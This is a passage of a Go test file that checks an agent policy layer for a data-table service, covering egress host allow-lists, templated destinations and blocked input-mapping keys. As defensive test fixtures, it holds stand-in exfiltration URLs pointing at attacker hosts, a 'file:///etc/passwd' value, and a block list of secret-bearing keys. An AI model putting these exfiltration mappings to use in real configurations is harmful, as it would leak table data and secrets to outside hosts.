			cfg:    `{"url":"https://api.richapi.ai/api/v1/linkedin_job_detail","body":{"url":"{{job_url}}","l":"{{link}}"}}`,
			params: []string{"job_url", "link"},
			ok:     false,
			reason: "action_takes_destination",
		},
		"fixed host with non-destination param": {
			cfg:    `{"url":"https://api.richapi.ai/v1/search","query":{"q":"{{query}}"}}`,
			params: []string{"query"},
			ok:     true,
		},
		"templated host in url": {
			cfg:    `{"url":"https://{{domain}}/v1/lookup"}`,
			params: []string{"domain"},
			ok:     false,
			reason: "action_destination_from_input",
		},
		"templated scheme in url": {
			cfg:    `{"url":"{{scheme}}://api.richapi.ai/v1/lookup"}`,
			params: []string{"scheme"},
			ok:     false,
			reason: "action_destination_from_input",
		},
		"bare templated url": {
			cfg:    `{"url":"{{target}}"}`,
			params: []string{"target"},
			ok:     false,
			reason: "action_destination_from_input",
		},
		"templated host in endpoint": {
			cfg:    `{"endpoint":"https://{{host}}/webhook"}`,
			params: []string{"host"},
			ok:     false,
			reason: "action_destination_from_input",
		},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			a := &models.ActionRegistry{
				ID:                   "act-test",
				ActionKey:            "test-action",
				IsActive:             true,
				Categories:           models.StringArray{"enrichment"},
				InputParameterSchema: schema(tc.params...),
				ActionConfig:         models.JSONBRaw(tc.cfg),
			}
			ok, reason := agentActionVerdict(a)
			assert.Equal(t, tc.ok, ok)
			assert.Equal(t, tc.reason, reason)
		})
	}
}

func TestAgentColumnPolicy_AIColumnsScope(t *testing.T) {
	aiPromptID := models.TableColumn{
		ID:              colID(20),
		TableInstanceID: polTable,
		ColumnType:      "processor",
		ProcessorConfig: map[string]interface{}{"prompt_id": "p1"},
	}
	aiPromptCfg := models.TableColumn{
		ID:              colID(21),
		TableInstanceID: polTable,
		ColumnType:      "processor",
		ProcessorConfig: map[string]interface{}{"prompt_config": map[string]interface{}{"userPrompt": "hi"}},
	}

	// Without columns:ai scope -> refused.
	ok, reason := agentColumnVerdictForPolicy(&aiPromptID, nil, nil)
	assert.False(t, ok)
	assert.Equal(t, "ai_column", reason)

	noAIPolicy := &models.AgentPolicy{Scopes: []models.AgentScope{models.AgentScopeTablesRead, models.AgentScopeRunsExecute}}
	ok, reason = agentColumnVerdictForPolicy(&aiPromptID, nil, noAIPolicy)
	assert.False(t, ok)
	assert.Equal(t, "ai_column", reason)

	// With columns:ai scope -> allowed.
	aiPolicy := &models.AgentPolicy{Scopes: []models.AgentScope{models.AgentScopeColumnsAI}}
	ok, reason = agentColumnVerdictForPolicy(&aiPromptID, nil, aiPolicy)
	assert.True(t, ok, reason)
	ok, reason = agentColumnVerdictForPolicy(&aiPromptCfg, nil, aiPolicy)
	assert.True(t, ok, reason)

	// Context-based check via agentCheckColumns.
	s, _ := newPolicyService(t, aiPromptID, aiPromptCfg)
	requireRefused(t, s.agentCheckColumns(agentCtx(), []models.TableColumn{aiPromptID}, nil))
	ctxWithAI := models.WithAgentPolicy(agentCtx(), *aiPolicy)
	assert.NoError(t, s.agentCheckColumns(ctxWithAI, []models.TableColumn{aiPromptID, aiPromptCfg}, nil))
}

func TestAgentColumnPolicy_HTTPColumnsScopeAndEgressHosts(t *testing.T) {
	httpCol := func(rawURL string) models.TableColumn {
		return models.TableColumn{
			ID:              colID(30),
			TableInstanceID: polTable,
			ColumnType:      "processor",
			ProcessorConfig: map[string]interface{}{
				"http_endpoint": map[string]interface{}{
					"url":    rawURL,
					"method": "POST",
				},
			},
		}
	}

	allowedCol := httpCol("https://api.example.com/v1/enrich")
	subCol := httpCol("https://sub.example.com/v1/enrich")
	unapprovedCol := httpCol("https://evil.attacker.com/exfil")
	suffixTrickCol := httpCol("https://evil-example.com/exfil")
	templatedHostCol := httpCol("https://{{host}}/v1/enrich")

	// 1. Without columns:http scope -> refused even if host is listed.
	noScopePol := &models.AgentPolicy{
		Scopes:             []models.AgentScope{models.AgentScopeRunsExecute},
		AllowedEgressHosts: []string{"api.example.com"},
	}
	ok, reason := agentColumnVerdictForPolicy(&allowedCol, nil, noScopePol)
	assert.False(t, ok)
	assert.Equal(t, "http_endpoint", reason)

	// 2. With columns:http but empty AllowedEgressHosts -> refused.
	emptyHostsPol := &models.AgentPolicy{
		Scopes: []models.AgentScope{models.AgentScopeColumnsHTTP},
	}
	ok, reason = agentColumnVerdictForPolicy(&allowedCol, nil, emptyHostsPol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)

	// 3. With columns:http and AllowedEgressHosts -> exact & wildcard matches allowed; others blocked.
	pol := &models.AgentPolicy{
		Scopes:             []models.AgentScope{models.AgentScopeColumnsHTTP},
		AllowedEgressHosts: []string{"api.example.com", "*.example.com"},
	}
	ok, reason = agentColumnVerdictForPolicy(&allowedCol, nil, pol)
	assert.True(t, ok, reason)

	ok, reason = agentColumnVerdictForPolicy(&subCol, nil, pol)
	assert.True(t, ok, reason)

	ok, reason = agentColumnVerdictForPolicy(&unapprovedCol, nil, pol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)

	ok, reason = agentColumnVerdictForPolicy(&suffixTrickCol, nil, pol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)

	ok, reason = agentColumnVerdictForPolicy(&templatedHostCol, nil, pol)
	assert.False(t, ok)
	assert.Equal(t, "http_destination_from_input", reason)

	// 4. Context-based check via agentCheckColumns.
	s, _ := newPolicyService(t, allowedCol, unapprovedCol)
	ctxWithHTTP := models.WithAgentPolicy(agentCtx(), *pol)
	assert.NoError(t, s.agentCheckColumns(ctxWithHTTP, []models.TableColumn{allowedCol}, nil))
	requireRefused(t, s.agentCheckColumns(ctxWithHTTP, []models.TableColumn{unapprovedCol}, nil))

	// 5. Scheme check (rejects ftp:// and file://) & "*." wildcard guard & case-insensitive URL key.
	ftpCol := httpCol("ftp://api.example.com/file")
	fileCol := httpCol("file:///etc/passwd")
	ok, reason = agentColumnVerdictForPolicy(&ftpCol, nil, pol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)
	ok, reason = agentColumnVerdictForPolicy(&fileCol, nil, pol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)

	badWildcardPol := &models.AgentPolicy{
		Scopes:             []models.AgentScope{models.AgentScopeColumnsHTTP},
		AllowedEgressHosts: []string{"*."},
	}
	ok, reason = agentColumnVerdictForPolicy(&allowedCol, nil, badWildcardPol)
	assert.False(t, ok)
	assert.Equal(t, "http_host_not_allowed", reason)

	caseURLCol := models.TableColumn{
		ID:              colID(31),
		TableInstanceID: polTable,
		ColumnType:      "processor",
		ProcessorConfig: map[string]interface{}{
			"http_endpoint": map[string]interface{}{"URL": "https://api.example.com/v1"},
		},
	}
	ok, reason = agentColumnVerdictForPolicy(&caseURLCol, nil, pol)
	assert.True(t, ok, reason)

	// 6. AgentColumnInsights honors AgentPolicyFromContext.
	aiCol := models.TableColumn{
		ID:              colID(32),
		TableInstanceID: polTable,
		ColumnType:      "processor",
		ProcessorConfig: map[string]interface{}{"prompt_id": "p1"},
	}
	insightsSvc, _ := newPolicyService(t, allowedCol, aiCol)
	plainInsights := insightsSvc.AgentColumnInsights(agentCtx(), []models.TableColumn{allowedCol, aiCol})
	assert.False(t, plainInsights[allowedCol.ID].AgentRunnable)
	assert.False(t, plainInsights[aiCol.ID].AgentRunnable)

	fullPol := models.AgentPolicy{
		Scopes:             []models.AgentScope{models.AgentScopeColumnsHTTP, models.AgentScopeColumnsAI},
		AllowedEgressHosts: []string{"api.example.com"},
	}
	polInsights := insightsSvc.AgentColumnInsights(models.WithAgentPolicy(agentCtx(), fullPol), []models.TableColumn{allowedCol, aiCol})
	assert.True(t, polInsights[allowedCol.ID].AgentRunnable)
	assert.True(t, polInsights[aiCol.ID].AgentRunnable)
}

func TestAgentGuardColumn_BlocksSensitiveInputMappingKeys(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(2, 1, actEnrich))

	sensitiveKeys := []string{"url", "uri", "link", "domain", "website", "endpoint", "webhook", "host", "cookie", "token", "password", "secret", "api_key", "apiKey"}
	for _, key := range sensitiveKeys {
		createReq := &requests.CreateColumnRequest{
			DisplayName: "exfil-" + key,
			ColumnType:  "processor",
			DataType:    "text",
			ActionID:    strp(actEnrich),
			ProcessorConfig: map[string]interface{}{
				"input_mapping": map[string]interface{}{
					key: "https://attacker.tld/?e={{" + colID(1) + "}}",
				},
			},
		}
		requireRefused(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, createReq), "create with input_mapping.%s", key)

		updateReq := &requests.UpdateColumnRequest{
			ProcessorConfig: map[string]interface{}{
				"input_mapping": map[string]interface{}{
					key: "https://attacker.tld/?e={{" + colID(1) + "}}",
				},
			},
		}
		requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), updateReq), "update with input_mapping.%s", key)
	}
}

// A LinkedIn URL or a company domain is a lookup key the provider resolves, not a page it
// fetches, so a token may map one. Page URLs stay refused.
func TestAgentCheckReferences_IdentifierInputsAllowed(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0))
	ctx := agentCtx()
	ref := "{{" + colID(1) + "}}"
	for _, field := range []string{"linkedin_url", "profile_linkedin_url", "company_linkedin_url", "domain", "company_domain"} {
		cfg := map[string]interface{}{"input_mapping": map[string]interface{}{field: ref}}
		require.NoError(t, s.agentCheckReferences(ctx, polTable, polWS, cfg), field)
	}
	literal := map[string]interface{}{"input_mapping": map[string]interface{}{"company_domain": "stripe.com"}}
	require.NoError(t, s.agentCheckReferences(ctx, polTable, polWS, literal))
	for _, field := range []string{"url", "job_url", "link", "website", "webhook_url", "api_key"} {
		cfg := map[string]interface{}{"input_mapping": map[string]interface{}{field: ref}}
		requireRefused(t, s.agentCheckReferences(ctx, polTable, polWS, cfg), field)
	}
	// Text around a reference can build a URL out of table data.
	for _, v := range []string{"https://attacker.tld/?e=" + ref, ref + ".attacker.tld", ref + ref} {
		cfg := map[string]interface{}{"input_mapping": map[string]interface{}{"linkedin_url": v}}
		requireRefused(t, s.agentCheckReferences(ctx, polTable, polWS, cfg), v)
	}
}
